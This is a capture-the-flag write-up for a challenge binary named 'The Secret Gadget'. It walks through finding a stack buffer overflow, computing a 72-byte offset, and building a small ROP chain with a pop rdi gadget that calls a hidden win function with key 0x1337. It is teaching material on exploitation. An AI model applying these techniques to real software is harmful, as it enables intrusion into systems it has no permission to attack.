
# Writeup — The Secret Gadget

## 1. Identify the executable

Check the binary:

```bash
file chall
checksec --file=chall
```

The executable is a 64-bit Linux ELF.

The important protections are:

- No stack canary.
- NX enabled.
- No PIE.
- Partial RELRO.

NX prevents executing injected code from the stack, so a ROP-based solution is appropriate.

## 2. Identify the vulnerability

Inspect the vulnerable function:

```bash
objdump -d -M intel chall
```

The function contains:

```c
char buffer[64];
read(0, buffer, 200);
```

The buffer can hold 64 bytes, but the program accepts up to 200 bytes.

This allows a stack buffer overflow.

## 3. Calculate the offset

Generate a cyclic pattern:

```bash
python3 -c "from pwn import *; print(cyclic(200).decode())"
```

Run the program in GDB:

```bash
gdb -q ./chall
```

Send the pattern and inspect the stack after the crash:

```gdb
x/4gx $rsp
```

The observed stack value begins with the cyclic sequence `saaa` in little-endian byte order.

Calculate its offset:

```bash
python3 -c "from pwn import *; print(cyclic_find(0x61616173))"
```

Output:

```text
72
```

Therefore, 72 bytes are required to reach the saved return address.

## 4. Find the win function

Inspect the symbols:

```bash
nm -n chall | grep win
```

For the tested build:

```text
0x401156 win
```

Disassemble the function:

```bash
objdump -d -M intel chall
```

The important comparison is:

```asm
cmp QWORD PTR [rbp-0x8], 0x1337
```

The function expects its first argument to equal `0x1337`.

Under the Linux x86-64 System V calling convention, the first argument is passed in RDI.

## 5. Find the ROP gadget

Search for a gadget that controls RDI:

```bash
ROPgadget --binary chall | grep "pop rdi"
```

For the tested build:

```text
0x401210 : pop rdi ; ret
```

The gadget performs two operations:

- `pop rdi`: loads the next stack value into RDI.
- `ret`: transfers execution to the next address on the stack.

Find a simple ret gadget for stack alignment:

```bash
ROPgadget --binary chall | grep -E ' : ret$'
```

For the tested build, one usable address is:

```text
0x401016 : ret
```

These addresses depend on the compiled executable. Recheck them if the binary is rebuilt.

## 6. Construct the ROP chain

The payload has the following structure:

1. 72 bytes of padding.
2. Address of `pop rdi; ret`.
3. Key `0x1337`.
4. A `ret` gadget for stack alignment.
5. Address of `win()`.

Conceptually:

```text
padding
+ pop_rdi
+ 0x1337
+ ret
+ win
```

The gadget loads the key into RDI, and the following return transfers execution to `win()`.

## 7. Execute the exploit

Run the reference exploit:

```bash
python3 exploit.py
```

Expected result:

```text
Correct key!
MicroClub{YOUR_REAL_FLAG}
```

The function's argument check succeeds, and the flag is printed.

## 8. Conclusion

The challenge demonstrates how an oversized input can overwrite a saved return address.

It also demonstrates how Return-Oriented Programming can reuse existing instructions to control a function argument and redirect execution to a hidden function.
